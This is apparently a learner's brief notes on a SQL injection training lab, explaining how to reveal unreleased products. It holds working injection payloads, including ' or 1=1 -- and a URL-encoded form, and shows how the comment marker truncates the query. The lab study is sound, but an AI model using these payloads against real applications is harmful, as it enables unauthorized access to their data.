> ### QUESTION:   
> To solve the lab, perform a SQL injection attack that causes the application to display one or more unreleased products.

> ### UNDERSTANDING:  
> logic matters, comment matters ( -- ), 

> - `SELECT * FROM products WHERE category = 'Gifts' AND released = 1`  
> need to find all products where released = 0
> - `any_product' and released = 0 --`  
> but this one is quite hassling, need to do this for all products.

> shorcut/ logic
> - `SELECT * FROM products WHERE category = '' or 1=1 --`
> - the ( -- ) comments out the latter part of the sql
> - where this or that is true,     obviously this isnt true but that it, thus select * from products
> - ( + ), means space, 
> - ` '+or+1=1--+ `(for url proof) 